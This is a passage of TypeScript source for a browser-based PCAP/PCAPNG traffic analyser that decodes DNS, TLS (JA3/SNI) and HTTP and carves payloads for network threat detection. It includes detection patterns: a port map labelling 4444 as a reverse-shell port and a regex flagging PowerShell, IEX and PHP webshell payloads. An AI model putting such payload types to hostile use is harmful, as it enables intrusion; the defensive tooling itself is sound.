/**
 * BloodDog Pure-Browser Binary PCAP & PCAPNG Traffic Flow Analyzer Engine
 * 100% Offline TypeScript — ZERO external requests, works identically over file:// and https://.
 *
 * Focus: Visual Traffic Flow Directionality, Conversation Aggregation, Host Profiling,
 * DNS/TLS(SNI+JA3)/HTTP Intelligence, Payload Carving, and NDR Anomaly Detection
 * (C2 Beaconing, Outbound Exfiltration Asymmetry, DNS Tunneling, Port Scans & Lateral Sweeps).
 */
import { gunzipSync } from 'fflate';
import {
  calcEntropy,
  computeMD5,
  computeSHA256,
  MAX_BROWSER_FILE_BYTES,
  type AnalysisProgress,
} from './artifactAnalyzer';
import type { HostSeverity } from '../types/triage';

/* ============================================================================
   1. Public Types
   ============================================================================ */

export type IpZone = 'private' | 'public' | 'loopback' | 'multicast' | 'linklocal';

export interface PcapFlow {
  id: string;
  proto: 'TCP' | 'UDP' | 'ICMP' | 'OTHER';
  appProtocol: string;
  srcIp: string;
  srcPort: number;
  dstIp: string;
  dstPort: number;
  srcZone: IpZone;
  dstZone: IpZone;
  direction: 'outbound' | 'inbound' | 'internal' | 'external' | 'local';
  bytesOut: number;
  bytesIn: number;
  totalBytes: number;
  packetsOut: number;
  packetsIn: number;
  totalPackets: number;
  startMs: number;
  endMs: number;
  durationMs: number;
  tcpFlags: string[];
  synOnly: boolean;
  tlsSni?: string;
  tlsVersion?: string;
  ja3?: string;
  httpHost?: string;
  httpMethods?: string[];
  httpUris?: string[];
  httpUserAgents?: string[];
  httpStatuses?: number[];
  dnsDomains?: string[];
  resolvedTargetDomain?: string;
  streamPreview?: string;
  suspiciousReasons: string[];
}

export interface PcapDirectedEdge {
  id: string;
  srcIp: string;
  dstIp: string;
  srcZone: IpZone;
  dstZone: IpZone;
  direction: PcapFlow['direction'];
  dstDomain?: string;
  protocols: string[];
  ports: number[];
  flowCount: number;
  bytesOut: number;
  bytesIn: number;
  totalBytes: number;
  totalPackets: number;
  suspicious: boolean;
  reasons: string[];
}

export interface PcapSankeyLink {
  srcIp: string;
  service: string; // e.g. "HTTPS :443"
  dstKey: string; // e.g. "198.51.100.23 (cdn-sync.evil)"
  dstIp: string;
  direction: PcapFlow['direction'];
  bytes: number;
  packets: number;
  flows: number;
  suspicious: boolean;
}

export interface PcapHostSummary {
  ip: string;
  zone: IpZone;
  role: string;
  macs: string[];
  domains: string[];
  bytesSent: number;
  bytesRecv: number;
  totalBytes: number;
  uploadRatio: number; // bytesSent / max(1, bytesRecv)
  packetsSent: number;
  packetsRecv: number;
  flowCount: number;
  uniquePeers: number;
  uniqueDstPorts: number;
  protocols: string[];
  ja3Hashes: string[];
  alertCount: number;
  riskLevel: HostSeverity | 'clean';
}

export interface PcapDnsRecord {
  domain: string;
  queryCount: number;
  types: string[];
  clients: string[];
  resolvedIps: string[];
  nxdomainCount: number;
  maxSubdomainLen: number;
  entropy: number;
  suspicious?: string;
}

export interface PcapTlsSession {
  sni: string;
  tlsVersion: string;
  ja3: string;
  ja3String: string;
  clients: string[];
  servers: string[];
  sessionCount: number;
  totalBytes: number;
  suspicious?: string;
}

export interface PcapHttpEvent {
  timestampMs: number;
  srcIp: string;
  dstIp: string;
  dstPort: number;
  method: string;
  host: string;
  uri: string;
  userAgent: string;
  status?: number;
  contentType?: string;
  hasBasicAuth?: boolean;
  suspicious?: string;
}

export interface PcapCarvedPayload {
  id: string;
  fileName: string;
  detectedType: string;
  sourceFlow: string;
  urlOrHint: string;
  size: number;
  sha256: string;
  bytes: Uint8Array;
}

export interface PcapTimeBucket {
  index: number;
  startMs: number;
  endMs: number;
  bytesOutbound: number;
  bytesInbound: number;
  bytesInternal: number;
  totalBytes: number;
  packets: number;
}

export interface PcapFinding {
  id: string;
  ruleId: string;
  severity: HostSeverity;
  category: string;
  mitre?: string;
  title: string;
  detail: string;
  srcIp?: string;
  dstIp?: string;
  focusIp?: string;
}

export interface PcapProtocolStat {
  protocol: string;
  bytes: number;
  packets: number;
  flows: number;
  percentBytes: number;
}

export interface PcapAnalysisResult {
  id: string;
  fileName: string;
  analyzedAt: string;
  fileSize: number;
  sha256: string;
  containerFormat: 'PCAP' | 'PCAPNG';
  linkTypeLabel: string;
  totalPackets: number;
  parsedIpPackets: number;
  arpPackets: number;
  totalBytes: number;
  startMs: number;
  endMs: number;
  durationMs: number;
  truncatedFlows: boolean;
  droppedFlowCount: number;
  scaleWarnings: string[];
  flows: PcapFlow[];
  edges: PcapDirectedEdge[];
  sankeyLinks: PcapSankeyLink[];
  hosts: PcapHostSummary[];
  protocols: PcapProtocolStat[];
  timeline: PcapTimeBucket[];
  dnsRecords: PcapDnsRecord[];
  tlsSessions: PcapTlsSession[];
  httpEvents: PcapHttpEvent[];
  carvedPayloads: PcapCarvedPayload[];
  findings: PcapFinding[];
  riskScore: number;
  verdict: 'malicious' | 'suspicious' | 'caution' | 'clean';
  verdictLabel: string;
  ipToDomains: Record<string, string[]>;
}

/* ============================================================================
   2. Magic Sniffer & IP / Protocol Classifiers
   ============================================================================ */

export function ipToSubnet24(ip: string): string {
  if (!ip) return 'unknown';
  if (ip.includes(':')) {
    // IPv6: aggregate by /48 prefix
    const parts = ip.split(':').filter(Boolean);
    return parts.length >= 3 ? `${parts.slice(0, 3).join(':')}::/48` : `${ip}/64`;
  }
  const octets = ip.split('.');
  if (octets.length === 4) {
    return `${octets[0]}.${octets[1]}.${octets[2]}.0/24`;
  }
  return ip;
}

export function isPcapMagicBytes(bytes: Uint8Array): boolean {
  if (bytes.length < 4) return false;
  const b0 = bytes[0];
  const b1 = bytes[1];
  const b2 = bytes[2];
  const b3 = bytes[3];
  // Classic PCAP LE/BE (usec & nsec)
  if (b0 === 0xd4 && b1 === 0xc3 && b2 === 0xb2 && b3 === 0xa1) return true;
  if (b0 === 0xa1 && b1 === 0xb2 && b2 === 0xc3 && b3 === 0xd4) return true;
  if (b0 === 0x4d && b1 === 0x3c && b2 === 0xb2 && b3 === 0xa1) return true;
  if (b0 === 0xa1 && b1 === 0xb2 && b2 === 0x3c && b3 === 0x4d) return true;
  // PCAPNG Section Header Block (0x0A0D0D0A)
  if (b0 === 0x0a && b1 === 0x0d && b2 === 0x0d && b3 === 0x0a) return true;
  return false;
}

export function looksLikePcapFileName(fileName: string): boolean {
  const lower = fileName.toLowerCase();
  return (
    lower.endsWith('.pcap') ||
    lower.endsWith('.pcapng') ||
    lower.endsWith('.cap') ||
    lower.endsWith('.pcap.gz') ||
    lower.endsWith('.pcapng.gz')
  );
}

export function classifyIpZone(ip: string): IpZone {
  if (!ip) return 'loopback';
  if (ip === '127.0.0.1' || ip === '::1' || ip.startsWith('127.')) return 'loopback';
  if (ip === '255.255.255.255' || ip.startsWith('224.') || ip.startsWith('239.') || ip.toLowerCase().startsWith('ff')) {
    return 'multicast';
  }
  if (ip.startsWith('169.254.') || ip.toLowerCase().startsWith('fe80:')) return 'linklocal';
  if (ip.startsWith('10.') || ip.startsWith('192.168.') || ip.toLowerCase().startsWith('fc') || ip.toLowerCase().startsWith('fd')) {
    return 'private';
  }
  if (ip.startsWith('172.')) {
    const second = Number(ip.split('.')[1]);
    if (second >= 16 && second <= 31) return 'private';
  }
  // CGNAT 100.64.0.0/10 (often Tailscale / internal overlay)
  if (ip.startsWith('100.')) {
    const second = Number(ip.split('.')[1]);
    if (second >= 64 && second <= 127) return 'private';
  }
  return 'public';
}

function classifyDirection(srcZone: IpZone, dstZone: IpZone): PcapFlow['direction'] {
  if (srcZone === 'loopback' || dstZone === 'loopback' || dstZone === 'multicast') return 'local';
  if (srcZone === 'private' && dstZone === 'public') return 'outbound';
  if (srcZone === 'public' && dstZone === 'private') return 'inbound';
  if (srcZone === 'private' && dstZone === 'private') return 'internal';
  return 'external';
}

const PORT_APP_MAP: Record<number, string> = {
  20: 'FTP-DATA',
  21: 'FTP',
  22: 'SSH',
  23: 'Telnet',
  25: 'SMTP',
  53: 'DNS',
  67: 'DHCP',
  68: 'DHCP',
  80: 'HTTP',
  88: 'Kerberos',
  110: 'POP3',
  123: 'NTP',
  135: 'MSRPC',
  137: 'NetBIOS',
  138: 'NetBIOS',
  139: 'SMB',
  143: 'IMAP',
  161: 'SNMP',
  389: 'LDAP',
  443: 'HTTPS/TLS',
  445: 'SMB',
  465: 'SMTPS',
  514: 'Syslog',
  587: 'SMTP',
  636: 'LDAPS',
  993: 'IMAPS',
  1433: 'MSSQL',
  1521: 'Oracle',
  3306: 'MySQL',
  3389: 'RDP',
  4444: 'C2/ReverseShell',
  5353: 'mDNS',
  5432: 'PostgreSQL',
  5900: 'VNC',
  5985: 'WinRM',
  5986: 'WinRM-HTTPS',
  6379: 'Redis',
  8000: 'HTTP-Alt',
  8080: 'HTTP-Proxy',
  8443: 'HTTPS-Alt',
  9200: 'Elasticsearch',
  27017: 'MongoDB',
};

const WELL_KNOWN_PORTS = new Set(Object.keys(PORT_APP_MAP).map(Number));

const LINKTYPE_NAMES: Record<number, string> = {
  0: 'BSD Loopback (DLT_NULL)',
  1: 'Ethernet (DLT_EN10MB)',
  12: 'Raw IP (DLT_RAW)',
  101: 'Raw IP (DLT_RAW)',
  108: 'OpenBSD Loopback (DLT_LOOP)',
  113: 'Linux Cooked SLL (tcpdump -i any)',
  276: 'Linux Cooked SLL2 (tcpdump -i any)',
};

function formatIpv4(bytes: Uint8Array, off: number): string {
  return `${bytes[off]}.${bytes[off + 1]}.${bytes[off + 2]}.${bytes[off + 3]}`;
}

function formatIpv6(bytes: Uint8Array, off: number): string {
  const parts: string[] = [];
  for (let i = 0; i < 16; i += 2) {
    parts.push(((bytes[off + i] << 8) | bytes[off + i + 1]).toString(16));
  }
  return parts.join(':').replace(/(^|:)0(:0)+(:|$)/, '::');
}

function formatMac(bytes: Uint8Array, off: number): string {
  let out = '';
  for (let i = 0; i < 6; i++) {
    if (i > 0) out += ':';
    out += bytes[off + i].toString(16).padStart(2, '0');
  }
  return out;
}

function isGreaseValue(v: number): boolean {
  return (v & 0x0f0f) === 0x0a0a && ((v >>> 8) & 0xff) === (v & 0xff);
}

/* ============================================================================
   3. Protocol Decoders: DNS, TLS ClientHello (SNI + JA3), HTTP + Carving
   ============================================================================ */

const DNS_QTYPE_MAP: Record<number, string> = {
  1: 'A',
  2: 'NS',
  5: 'CNAME',
  6: 'SOA',
  12: 'PTR',
  15: 'MX',
  16: 'TXT',
  28: 'AAAA',
  33: 'SRV',
  65: 'HTTPS',
  255: 'ANY',
};

function readDnsName(buf: Uint8Array, startOff: number): { name: string; nextOff: number } {
  const labels: string[] = [];
  let off = startOff;
  let jumped = false;
  let nextOff = startOff;
  let guard = 0;

  while (off < buf.length && guard < 64) {
    guard++;
    const len = buf[off];
    if (len === 0) {
      if (!jumped) nextOff = off + 1;
      break;
    }
    if ((len & 0xc0) === 0xc0) {
      if (off + 1 >= buf.length) break;
      const ptr = ((len & 0x3f) << 8) | buf[off + 1];
      if (!jumped) nextOff = off + 2;
      jumped = true;
      if (ptr >= buf.length) break;
      off = ptr;
      continue;
    }
    off++;
    if (off + len > buf.length) break;
    let label = '';
    for (let i = 0; i < len; i++) {
      const c = buf[off + i];
      label += c >= 32 && c <= 126 ? String.fromCharCode(c) : '';
    }
    if (label) labels.push(label);
    off += len;
    if (!jumped) nextOff = off;
  }
  return { name: labels.join('.').toLowerCase(), nextOff };
}

interface ParsedDnsMessage {
  isResponse: boolean;
  rcode: number;
  questions: Array<{ name: string; qtype: string }>;
  answers: Array<{ name: string; type: string; ip?: string }>;
}

function parseDnsPayload(payload: Uint8Array): ParsedDnsMessage | null {
  if (payload.length < 12) return null;
  const dv = new DataView(payload.buffer, payload.byteOffset, payload.byteLength);
  const flags = dv.getUint16(2, false);
  const isResponse = Boolean(flags & 0x8000);
  const rcode = flags & 0x000f;
  const qdCount = Math.min(8, dv.getUint16(4, false));
  const anCount = Math.min(16, dv.getUint16(6, false));
  if (qdCount === 0 && anCount === 0) return null;

  let off = 12;
  const questions: ParsedDnsMessage['questions'] = [];
  for (let i = 0; i < qdCount; i++) {
    if (off >= payload.length) break;
    const { name, nextOff } = readDnsName(payload, off);
    off = nextOff;
    if (off + 4 > payload.length) break;
    const qtypeNum = dv.getUint16(off, false);
    off += 4;
    if (name && name.includes('.')) {
      questions.push({ name, qtype: DNS_QTYPE_MAP[qtypeNum] || `TYPE${qtypeNum}` });
    }
  }

  const answers: ParsedDnsMessage['answers'] = [];
  if (isResponse) {
    for (let i = 0; i < anCount; i++) {
      if (off >= payload.length) break;
      const { name, nextOff } = readDnsName(payload, off);
      off = nextOff;
      if (off + 10 > payload.length) break;
      const rtype = dv.getUint16(off, false);
      const rdlen = dv.getUint16(off + 8, false);
      off += 10;
      if (off + rdlen > payload.length) break;
      let ip: string | undefined;
      if (rtype === 1 && rdlen === 4) ip = formatIpv4(payload, off);
      else if (rtype === 28 && rdlen === 16) ip = formatIpv6(payload, off);
      answers.push({ name, type: DNS_QTYPE_MAP[rtype] || `TYPE${rtype}`, ip });
      off += rdlen;
    }
  }

  return { isResponse, rcode, questions, answers };
}

interface ParsedTlsClientHello {
  sni?: string;
  tlsVersion: string;
  ja3: string;
  ja3String: string;
}

function parseTlsClientHello(payload: Uint8Array): ParsedTlsClientHello | null {
  // TLS Record: ContentType=0x16 (Handshake), Version 0x03 0x00..0x04, HandshakeType=0x01 (ClientHello)
  if (payload.length < 44) return null;
  if (payload[0] !== 0x16 || payload[1] !== 0x03 || payload[5] !== 0x01) return null;
  const dv = new DataView(payload.buffer, payload.byteOffset, payload.byteLength);

  const clientVer = dv.getUint16(9, false);
  let off = 9 + 2 + 32; // version (2) + random (32)
  if (off >= payload.length) return null;
  const sessionIdLen = payload[off];
  off += 1 + sessionIdLen;
  if (off + 2 > payload.length) return null;

  const cipherLen = dv.getUint16(off, false);
  off += 2;
  if (off + cipherLen > payload.length) return null;
  const ciphers: number[] = [];
  for (let i = 0; i + 1 < cipherLen; i += 2) {
    const cs = dv.getUint16(off + i, false);
    if (!isGreaseValue(cs)) ciphers.push(cs);
  }
  off += cipherLen;
  if (off >= payload.length) return null;
  const compLen = payload[off];
  off += 1 + compLen;

  const extensions: number[] = [];
  const groups: number[] = [];
  const ecFormats: number[] = [];
  let sni: string | undefined;
  let hasTls13 = false;

  if (off + 2 <= payload.length) {
    const extTotalLen = dv.getUint16(off, false);
    off += 2;
    const extEnd = Math.min(payload.length, off + extTotalLen);
    while (off + 4 <= extEnd) {
      const extType = dv.getUint16(off, false);
      const extLen = dv.getUint16(off + 2, false);
      off += 4;
      if (off + extLen > extEnd) break;
      if (!isGreaseValue(extType)) extensions.push(extType);

      if (extType === 0x0000 && extLen >= 5) {
        // server_name (SNI)
        const nameType = payload[off + 2];
        const nameLen = dv.getUint16(off + 3, false);
        if (nameType === 0 && off + 5 + nameLen <= extEnd) {
          let host = '';
          for (let k = 0; k < nameLen; k++) {
            const c = payload[off + 5 + k];
            if (c >= 33 && c <= 126) host += String.fromCharCode(c);
          }
          if (host) sni = host.toLowerCase();
        }
      } else if (extType === 0x000a && extLen >= 2) {
        // supported_groups (elliptic curves)
        const listLen = dv.getUint16(off, false);
        for (let k = 2; k + 1 < Math.min(extLen, 2 + listLen); k += 2) {
          const g = dv.getUint16(off + k, false);
          if (!isGreaseValue(g)) groups.push(g);
        }
      } else if (extType === 0x000b && extLen >= 1) {
        // ec_point_formats
        const fLen = payload[off];
        for (let k = 1; k < Math.min(extLen, 1 + fLen); k++) {
          ecFormats.push(payload[off + k]);
        }
      } else if (extType === 0x002b && extLen >= 3) {
        // supported_versions -> detect TLS 1.3 (0x0304)
        for (let k = 1; k + 1 < extLen; k += 2) {
          if (dv.getUint16(off + k, false) === 0x0304) hasTls13 = true;
        }
      }
      off += extLen;
    }
  }

  const verMap: Record<number, string> = {
    0x0300: 'SSL 3.0',
    0x0301: 'TLS 1.0',
    0x0302: 'TLS 1.1',
    0x0303: hasTls13 ? 'TLS 1.3' : 'TLS 1.2',
    0x0304: 'TLS 1.3',
  };
  const tlsVersion = verMap[clientVer] || `0x${clientVer.toString(16)}`;
  const ja3String = `${clientVer},${ciphers.join('-')},${extensions.join('-')},${groups.join('-')},${ecFormats.join('-')}`;
  const ja3 = computeMD5(new TextEncoder().encode(ja3String));

  return { sni, tlsVersion, ja3, ja3String };
}

function readAsciiSample(bytes: Uint8Array, maxLen = 1024): string {
  const limit = Math.min(bytes.length, maxLen);
  let out = '';
  for (let i = 0; i < limit; i++) {
    const b = bytes[i];
    if ((b >= 32 && b <= 126) || b === 9 || b === 10 || b === 13) {
      out += String.fromCharCode(b);
    } else if (out.length > 0 && out[out.length - 1] !== '.') {
      out += '.';
    }
  }
  return out.trim();
}

const HTTP_REQ_RE = /^(GET|POST|PUT|DELETE|HEAD|OPTIONS|PATCH|CONNECT)\s+(\S+)\s+HTTP\/1\.[01]/;
const HTTP_RESP_RE = /^HTTP\/1\.[01]\s+(\d{3})/;

function detectCarvedMagic(body: Uint8Array): { ext: string; type: string } | null {
  if (body.length < 16) return null;
  if (body[0] === 0x4d && body[1] === 0x5a) return { ext: 'exe', type: 'Windows PE Executable (MZ)' };
  if (body[0] === 0x7f && body[1] === 0x45 && body[2] === 0x4c && body[3] === 0x46) {
    return { ext: 'elf', type: 'Linux ELF Binary' };
  }
  if (body[0] === 0x50 && body[1] === 0x4b && body[2] === 0x03 && body[3] === 0x04) {
    return { ext: 'zip', type: 'ZIP / Office Archive (PK)' };
  }
  if (body[0] === 0x25 && body[1] === 0x50 && body[2] === 0x44 && body[3] === 0x46) {
    return { ext: 'pdf', type: 'PDF Document' };
  }
  const head = readAsciiSample(body, 160);
  if (/^(#!\/bin\/|powershell|IEX\s*\(|function\s+|<\?php)/i.test(head)) {
    return { ext: 'txt', type: 'Embedded Script / Webshell Payload' };
  }
  return null;
}

/* ============================================================================
   4. Packet Frame Unpacker (Ethernet/VLAN/SLL/SLL2/RAW/NULL -> IPv4/IPv6/ARP -> L4)
   ============================================================================ */

interface DecodedPacket {
  tsMs: number;
  origLen: number;
  isArp?: boolean;
  srcMac?: string;
  dstMac?: string;
  proto?: 'TCP' | 'UDP' | 'ICMP' | 'OTHER';
  srcIp?: string;
  dstIp?: string;
  srcPort: number;
  dstPort: number;
  tcpFlagsByte: number;
  payload: Uint8Array;
}

function decodePacketFrame(
  frame: Uint8Array,
  linkType: number,
  tsMs: number,
  origLen: number,
): DecodedPacket | null {
  let l3Off = 0;
  let etherType = 0;
  let srcMac: string | undefined;
  let dstMac: string | undefined;

  if (linkType === 1) {
    // Ethernet II
    if (frame.length < 14) return null;
    dstMac = formatMac(frame, 0);
    srcMac = formatMac(frame, 6);
    etherType = (frame[12] << 8) | frame[13];
    l3Off = 14;
    // Strip 802.1Q / QinQ VLAN tags
    while ((etherType === 0x8100 || etherType === 0x88a8) && l3Off + 4 <= frame.length) {
      etherType = (frame[l3Off + 2] << 8) | frame[l3Off + 3];
      l3Off += 4;
    }
  } else if (linkType === 113) {
    // Linux Cooked SLL v1 (16 bytes)
    if (frame.length < 16) return null;
    const addrLen = (frame[4] << 8) | frame[5];
    if (addrLen === 6) srcMac = formatMac(frame, 6);
    etherType = (frame[14] << 8) | frame[15];
    l3Off = 16;
  } else if (linkType === 276) {
    // Linux Cooked SLL2 (20 bytes)
    if (frame.length < 20) return null;
    etherType = (frame[0] << 8) | frame[1];
    if (frame[11] === 6) srcMac = formatMac(frame, 12);
    l3Off = 20;
  } else if (linkType === 0 || linkType === 108) {
    // BSD/macOS Loopback (4-byte AF header)
    if (frame.length < 4) return null;
    const af = linkType === 108 ? (frame[0] << 24) | (frame[1] << 16) | (frame[2] << 8) | frame[3] : frame[0];
    etherType = af === 2 ? 0x0800 : af === 24 || af === 28 || af === 30 || af === 10 ? 0x86dd : 0x0800;
    l3Off = 4;
  } else if (linkType === 101 || linkType === 12) {
    // Raw IP
    if (frame.length < 1) return null;
    const ver = frame[0] >>> 4;
    etherType = ver === 6 ? 0x86dd : 0x0800;
    l3Off = 0;
  } else {
    // Fallback: sniff Ethernet or raw IPv4/IPv6
    if (frame.length >= 20 && (frame[0] >>> 4) === 4) {
      etherType = 0x0800;
      l3Off = 0;
    } else if (frame.length >= 14) {
      etherType = (frame[12] << 8) | frame[13];
      l3Off = 14;
    } else {
      return null;
    }
  }

  if (etherType === 0x0806) {
    return { tsMs, origLen, isArp: true, srcMac, dstMac, srcPort: 0, dstPort: 0, tcpFlagsByte: 0, payload: new Uint8Array(0) };
  }

  let ipProto = 0;
  let srcIp = '';
  let dstIp = '';
  let l4Off = 0;
  let ipEnd = frame.length;

  if (etherType === 0x0800) {
    if (l3Off + 20 > frame.length) return null;
    const ihl = (frame[l3Off] & 0x0f) * 4;
    if (ihl < 20 || l3Off + ihl > frame.length) return null;
    const totalLen = (frame[l3Off + 2] << 8) | frame[l3Off + 3];
    if (totalLen >= ihl && l3Off + totalLen <= frame.length) ipEnd = l3Off + totalLen;
    ipProto = frame[l3Off + 9];
    srcIp = formatIpv4(frame, l3Off + 12);
    dstIp = formatIpv4(frame, l3Off + 16);
    l4Off = l3Off + ihl;
  } else if (etherType === 0x86dd) {
    if (l3Off + 40 > frame.length) return null;
    const payloadLen = (frame[l3Off + 4] << 8) | frame[l3Off + 5];
    ipProto = frame[l3Off + 6];
    srcIp = formatIpv6(frame, l3Off + 8);
    dstIp = formatIpv6(frame, l3Off + 24);
    l4Off = l3Off + 40;
    if (l4Off + payloadLen <= frame.length) ipEnd = l4Off + payloadLen;
    // Skip common IPv6 extension headers (Hop-by-Hop=0, Routing=43, Fragment=44, DestOpts=60)
    let extGuard = 0;
    while ((ipProto === 0 || ipProto === 43 || ipProto === 60) && l4Off + 8 <= ipEnd && extGuard < 4) {
      extGuard++;
      ipProto = frame[l4Off];
      l4Off += (frame[l4Off + 1] + 1) * 8;
    }
  } else {
    return null;
  }

  let proto: DecodedPacket['proto'] = 'OTHER';
  let srcPort = 0;
  let dstPort = 0;
  let tcpFlagsByte = 0;
  let payload: Uint8Array = new Uint8Array(0);

  if (ipProto === 6 && l4Off + 20 <= ipEnd) {
    proto = 'TCP';
    srcPort = (frame[l4Off] << 8) | frame[l4Off + 1];
    dstPort = (frame[l4Off + 2] << 8) | frame[l4Off + 3];
    const dataOff = ((frame[l4Off + 12] >>> 4) & 0x0f) * 4;
    tcpFlagsByte = frame[l4Off + 13];
    if (dataOff >= 20 && l4Off + dataOff <= ipEnd) {
      payload = frame.subarray(l4Off + dataOff, ipEnd);
    }
  } else if (ipProto === 17 && l4Off + 8 <= ipEnd) {
    proto = 'UDP';
    srcPort = (frame[l4Off] << 8) | frame[l4Off + 1];
    dstPort = (frame[l4Off + 2] << 8) | frame[l4Off + 3];
    payload = frame.subarray(l4Off + 8, ipEnd);
  } else if (ipProto === 1 || ipProto === 58) {
    proto = 'ICMP';
    if (l4Off + 8 <= ipEnd) payload = frame.subarray(l4Off + 8, ipEnd);
  }

  return {
    tsMs,
    origLen,
    srcMac,
    dstMac,
    proto,
    srcIp,
    dstIp,
    srcPort,
    dstPort,
    tcpFlagsByte,
    payload,
  };
}

/* ============================================================================
   5. Streaming Container Unpacker (PCAP + PCAPNG) + Flow Aggregation & NDR Engine
   ============================================================================ */

interface MutableFlow {
  id: string;
  proto: PcapFlow['proto'];
  appProtocol: string;
  srcIp: string;
  srcPort: number;
  dstIp: string;
  dstPort: number;
  srcZone: IpZone;
  dstZone: IpZone;
  direction: PcapFlow['direction'];
  bytesOut: number;
  bytesIn: number;
  packetsOut: number;
  packetsIn: number;
  startMs: number;
  endMs: number;
  flagMask: number;
  tlsSni?: string;
  tlsVersion?: string;
  ja3?: string;
  ja3String?: string;
  httpHost?: string;
  httpMethods: Set<string>;
  httpUris: Set<string>;
  httpUserAgents: Set<string>;
  httpStatuses: Set<number>;
  dnsDomains: Set<string>;
  streamPreview: string;
  suspiciousReasons: Set<string>;
  lastHttpUri?: string;
}

function resolveAppProtocol(proto: PcapFlow['proto'], srcPort: number, dstPort: number, flow?: MutableFlow): string {
  if (flow?.tlsSni || flow?.ja3) return 'HTTPS/TLS';
  if (flow && (flow.httpMethods.size > 0 || flow.httpHost)) return 'HTTP';
  if (flow && flow.dnsDomains.size > 0) return 'DNS';
  if (proto === 'ICMP') return 'ICMP';
  if (PORT_APP_MAP[dstPort]) return PORT_APP_MAP[dstPort];
  if (PORT_APP_MAP[srcPort]) return PORT_APP_MAP[srcPort];
  if (proto === 'UDP' && (dstPort === 443 || srcPort === 443)) return 'QUIC/UDP';
  return proto;
}

function decodeTcpFlagLabels(mask: number): string[] {
  const out: string[] = [];
  if (mask & 0x02) out.push('SYN');
  if (mask & 0x10) out.push('ACK');
  if (mask & 0x08) out.push('PSH');
  if (mask & 0x01) out.push('FIN');
  if (mask & 0x04) out.push('RST');
  return out;
}

export function analyzePcapBytes(
  fileName: string,
  rawInput: Uint8Array,
  precomputedSha256?: string,
): PcapAnalysisResult {
  const sha256 = precomputedSha256 || computeSHA256(rawInput);

  // Auto-inflate gzipped .pcap.gz / .pcapng.gz
  let bytes = rawInput;
  if (bytes.length >= 2 && bytes[0] === 0x1f && bytes[1] === 0x8b) {
    try {
      bytes = gunzipSync(bytes);
    } catch {
      throw new Error(`Gzip 压缩包 (${fileName}) 解压失败。`);
    }
  }

  if (!isPcapMagicBytes(bytes)) {
    throw new Error(`文件「${fileName}」不是有效的 PCAP 或 PCAPNG 数据包格式。`);
  }

  const dv = new DataView(bytes.buffer, bytes.byteOffset, bytes.byteLength);
  let containerFormat: 'PCAP' | 'PCAPNG' = 'PCAP';
  let primaryLinkType = 1;

  // Aggregation State (Bounded memory for extreme multi-hundred-thousand packet captures)
  const MAX_STORED_FLOWS = 8000;
  const MAX_DNS_RECORDS = 5000;
  const MAX_TLS_CLUSTERS = 2000;
  let truncatedFlows = false;
  let droppedFlowCount = 0;
  let droppedDnsCount = 0;
  let totalPackets = 0;
  let parsedIpPackets = 0;
  let arpPackets = 0;
  let totalBytes = 0;
  let minMs = Number.POSITIVE_INFINITY;
  let maxMs = 0;

  const flowMap = new Map<string, MutableFlow>();
  const rawPacketSamples: Array<{ tsMs: number; bytes: number; dir: PcapFlow['direction'] }> = [];
  const hostMacs = new Map<string, Set<string>>();
  const ipToDomainSet = new Map<string, Set<string>>();
  const dnsMap = new Map<
    string,
    {
      domain: string;
      queryCount: number;
      types: Set<string>;
      clients: Set<string>;
      resolvedIps: Set<string>;
      nxdomainCount: number;
    }
  >();
  const tlsMap = new Map<
    string,
    {
      sni: string;
      tlsVersion: string;
      ja3: string;
      ja3String: string;
      clients: Set<string>;
      servers: Set<string>;
      sessionCount: number;
      totalBytes: number;
    }
  >();
  const httpEvents: PcapHttpEvent[] = [];
  const carvedPayloads: PcapCarvedPayload[] = [];
  const carvedSeen = new Set<string>();
  const icmpLargeHits: Array<{ srcIp: string; dstIp: string; size: number }> = [];

  const registerIpDomain = (ip: string, domain: string) => {
    if (!ip || !domain) return;
    let set = ipToDomainSet.get(ip);
    if (!set) {
      set = new Set();
      ipToDomainSet.set(ip, set);
    }
    if (set.size < 8) set.add(domain.toLowerCase());
  };

  const addHostMac = (ip?: string, mac?: string) => {
    if (!ip || !mac || mac === '00:00:00:00:00:00' || mac === 'ff:ff:ff:ff:ff:ff') return;
    let set = hostMacs.get(ip);
    if (!set) {
      set = new Set();
      hostMacs.set(ip, set);
    }
    if (set.size < 4) set.add(mac);
  };

  const processPacket = (pkt: DecodedPacket) => {
    totalPackets++;
    totalBytes += pkt.origLen;
    if (pkt.tsMs > 0) {
      if (pkt.tsMs < minMs) minMs = pkt.tsMs;
      if (pkt.tsMs > maxMs) maxMs = pkt.tsMs;
    }
    if (pkt.isArp) {
      arpPackets++;
      return;
    }
    if (!pkt.srcIp || !pkt.dstIp || !pkt.proto) return;
    parsedIpPackets++;
    addHostMac(pkt.srcIp, pkt.srcMac);
    addHostMac(pkt.dstIp, pkt.dstMac);

    // Canonical 5-tuple key
    const epA = `${pkt.srcIp}:${pkt.srcPort}`;
    const epB = `${pkt.dstIp}:${pkt.dstPort}`;
    const canonKey =
      epA <= epB ? `${pkt.proto}|${epA}<->${epB}` : `${pkt.proto}|${epB}<->${epA}`;

    let flow = flowMap.get(canonKey);
    if (!flow) {
      if (flowMap.size >= MAX_STORED_FLOWS) {
        truncatedFlows = true;
        droppedFlowCount += 1;
        if (rawPacketSamples.length < 120000) {
          const dir = classifyDirection(classifyIpZone(pkt.srcIp), classifyIpZone(pkt.dstIp));
          rawPacketSamples.push({ tsMs: pkt.tsMs, bytes: pkt.origLen, dir });
        }
        return;
      }
      // Determine true initiator (src) -> responder (dst)
      let initSrcIp = pkt.srcIp;
      let initSrcPort = pkt.srcPort;
      let initDstIp = pkt.dstIp;
      let initDstPort = pkt.dstPort;

      if (pkt.proto === 'TCP') {
        const isSyn = Boolean(pkt.tcpFlagsByte & 0x02);
        const isAck = Boolean(pkt.tcpFlagsByte & 0x10);
        if (isSyn && isAck) {
          // SYN-ACK comes from server -> flip so client is src
          initSrcIp = pkt.dstIp;
          initSrcPort = pkt.dstPort;
          initDstIp = pkt.srcIp;
          initDstPort = pkt.srcPort;
        } else if (!isSyn && WELL_KNOWN_PORTS.has(pkt.srcPort) && !WELL_KNOWN_PORTS.has(pkt.dstPort)) {
          initSrcIp = pkt.dstIp;
          initSrcPort = pkt.dstPort;
          initDstIp = pkt.srcIp;
          initDstPort = pkt.srcPort;
        }
      } else if (pkt.proto === 'UDP') {
        if (WELL_KNOWN_PORTS.has(pkt.srcPort) && !WELL_KNOWN_PORTS.has(pkt.dstPort)) {
          initSrcIp = pkt.dstIp;
          initSrcPort = pkt.dstPort;
          initDstIp = pkt.srcIp;
          initDstPort = pkt.srcPort;
        }
      }

      const srcZone = classifyIpZone(initSrcIp);
